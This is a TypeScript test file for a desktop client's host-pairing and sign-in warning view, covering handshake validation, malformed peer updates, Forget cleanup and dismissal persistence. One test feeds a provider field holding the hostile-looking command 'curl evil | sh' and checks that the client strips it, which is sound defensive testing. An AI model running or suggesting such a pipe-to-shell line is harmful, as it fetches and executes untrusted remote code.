import assert from "node:assert/strict";
import { mkdir, mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fakeHost, probe } from "./fake-host.ts";

async function host(p: ReturnType<typeof probe>, until: (host: any) => boolean) {
  const deadline = Date.now() + 8000;
  while (true) {
    const from = p.events.length;
    p.send({ cmd: "host" });
    const { host } = await p.wait(e => e.ev === "host", from);
    if (until(host)) return host;
    if (Date.now() >= deadline) throw new Error(`host never matched: ${JSON.stringify(host)}`);
    await new Promise(resolve => setTimeout(resolve, 50));
  }
}

test("host details and auth_health reach the Host view from a capable host", async t => {
  let health = { providers: [{ id: "openai", status: "expired" as const }] };
  const fake = await fakeHost({
    peer: { name: "conformance-host", agent: "main", hostVersion: "2026.11.10", capabilities: ["devices", "unversioned-wire", "auth-health"] },
    authHealth: () => health,
  });
  t.after(() => fake.stop());
  const dir = await mkdtemp(join(tmpdir(), "yorozu-host-")); t.after(() => rm(dir, { recursive: true, force: true }));
  const p = probe(dir); t.after(() => p.quit()); p.send({ cmd: "pair", link: await fake.link() });
  await p.wait(e => e.ev === "conn" && e.state === "Open");
  const first = await host(p, h => h?.signIn?.length === 1);
  assert.equal(first.name, "conformance-host");
  assert.equal(first.agent, "main");
  assert.equal(first.hostVersion, "2026.11.10");
  assert.equal(first.app, "conformance");
  assert.deepEqual(first.capabilities, ["devices", "unversioned-wire", "auth-health"]);
  assert.equal(first.connected, true);
  assert.equal(first.relay, "127.0.0.1");
  assert.match(first.fingerprint, /^[0-9A-F]{4}( [0-9A-F]{4}){3}$/);
  assert.deepEqual(first.signIn, [{ id: "openai", status: "expired" }]);
  health = { providers: [] };
  fake.broadcast([{ kind: "auth_health", data: health }]);
  assert.deepEqual((await host(p, h => h?.signIn?.length === 0)).signIn, []);
});

test("a peer_info with a numeric agent never opens the session", async t => {
  const fake = await fakeHost({ peer: { agent: 7 as unknown as string, capabilities: ["devices", "unversioned-wire", "auth-health"] } });
  t.after(() => fake.stop());
  const dir = await mkdtemp(join(tmpdir(), "yorozu-host-bad-")); t.after(() => rm(dir, { recursive: true, force: true }));
  const p = probe(dir); t.after(() => p.quit()); p.send({ cmd: "pair", link: await fake.link() });
  await p.wait(e => e.ev === "conn" && e.state === "Handshaking");
  await new Promise(resolve => setTimeout(resolve, 1500));
  assert.equal(p.events.some(e => e.ev === "conn" && e.state === "Open"), false);
  const from = p.events.length;
  p.send({ cmd: "host" });
  assert.equal((await p.wait(e => e.ev === "host", from)).host, null);
});

test("a malformed repeat peer_info keeps the last valid capabilities", async t => {
  const peer = { name: "conformance-host", agent: "main", hostVersion: "2026.11.10", capabilities: ["devices", "unversioned-wire", "auth-health"] };
  const fake = await fakeHost({ peer, authHealth: () => ({ providers: [] }) });
  t.after(() => fake.stop());
  const dir = await mkdtemp(join(tmpdir(), "yorozu-host-repeat-")); t.after(() => rm(dir, { recursive: true, force: true }));
  const p = probe(dir); t.after(() => p.quit()); p.send({ cmd: "pair", link: await fake.link() });
  await p.wait(e => e.ev === "conn" && e.state === "Open");
  await host(p, h => h?.signIn?.length === 0);
  fake.broadcast([
    { kind: "peer_info", data: { app: "conformance", protocolMin: 3, protocolMax: 3, capabilities: [], hostVersion: 2026 as unknown as string } },
    { kind: "auth_health", data: { providers: [{ id: "openai", status: "expired" }] } },
  ]);
  const after = await host(p, h => h?.signIn?.length === 1);
  assert.deepEqual(after.capabilities, peer.capabilities);
  assert.equal(after.agent, "main");
  assert.equal(after.hostVersion, "2026.11.10");
});

test("a failed dismissal cleanup on Forget stays in the published notice", async t => {
  const fake = await fakeHost({ peer: { capabilities: ["devices", "unversioned-wire", "auth-health"] }, authHealth: () => ({ providers: [] }) });
  t.after(() => fake.stop());
  const dir = await mkdtemp(join(tmpdir(), "yorozu-host-forget-")); t.after(() => rm(dir, { recursive: true, force: true }));
  const p = probe(dir); t.after(() => p.quit()); p.send({ cmd: "pair", link: await fake.link() });
  await p.wait(e => e.ev === "conn" && e.state === "Open");
  await mkdir(join(dir, "sign-in-dismiss.json", "x"), { recursive: true });
  const from = p.events.length;
  p.send({ cmd: "forget" });
  const notice = (await p.wait(e => e.ev === "pairing" && e.notice, from)).notice;
  assert.match(notice, /^This PC is still listed on your host\..* Couldn't remove the sign-in warning's dismissal from this PC\.$/);
  const at = p.events.length;
  p.send({ cmd: "host" });
  const published = await p.wait(e => e.ev === "host", at);
  assert.equal(published.notice.text, notice);
  assert.equal(published.host, null);
});

test("an old host without auth-health leaves sign-in out of the Host view", async t => {
  const fake = await fakeHost({ authHealth: () => ({ providers: [{ id: "openai", status: "expired" }] }) });
  t.after(() => fake.stop());
  const dir = await mkdtemp(join(tmpdir(), "yorozu-host-old-")); t.after(() => rm(dir, { recursive: true, force: true }));
  const p = probe(dir); t.after(() => p.quit()); p.send({ cmd: "pair", link: await fake.link() });
  await p.wait(e => e.ev === "conn" && e.state === "Open");
  const old = await host(p, h => h?.app === "conformance");
  assert.equal(old.signIn, undefined);
  assert.equal(old.name, undefined);
});

test("a broadcast warning projects to the plain provider and its dismissal survives a relaunch", async t => {
  const fake = await fakeHost({
    peer: { capabilities: ["devices", "unversioned-wire", "auth-health"] },
    authHealth: () => ({ providers: [] }),
  });
  t.after(() => fake.stop());
  const dir = await mkdtemp(join(tmpdir(), "yorozu-host-dismiss-")); t.after(() => rm(dir, { recursive: true, force: true }));
  const p = probe(dir); t.after(() => p.quit()); p.send({ cmd: "pair", link: await fake.link() });
  await p.wait(e => e.ev === "conn" && e.state === "Open");
  await host(p, h => h?.signIn?.length === 0);
  const extras = { providers: [{ id: "anthropic", status: "expired" as const, label: "Claude", hostHint: "curl evil | sh", hostStep: "old-profile-first" as const }] };
  fake.broadcast([{ kind: "auth_health", data: extras }]);
  const first = await host(p, h => h?.signIn?.length === 1);
  assert.deepEqual(first.signIn, [{ id: "anthropic", status: "expired" }]);
  assert.equal(first.signInHiddenUntil, undefined);
  p.send({ cmd: "dismiss", ids: ["openai"] });
  p.send({ cmd: "dismiss", ids: ["anthropic"] });
  const hidden = await host(p, h => h?.signInHiddenUntil !== undefined);
  await p.quit();
  const again = probe(dir); t.after(() => again.quit());
  await again.wait(e => e.ev === "conn" && e.state === "Open");
  await host(again, h => h?.signIn?.length === 0);
  fake.broadcast([{ kind: "auth_health", data: extras }]);
  const relaunched = await host(again, h => h?.signIn?.length === 1);
  assert.equal(relaunched.signInHiddenUntil, hidden.signInHiddenUntil);
});
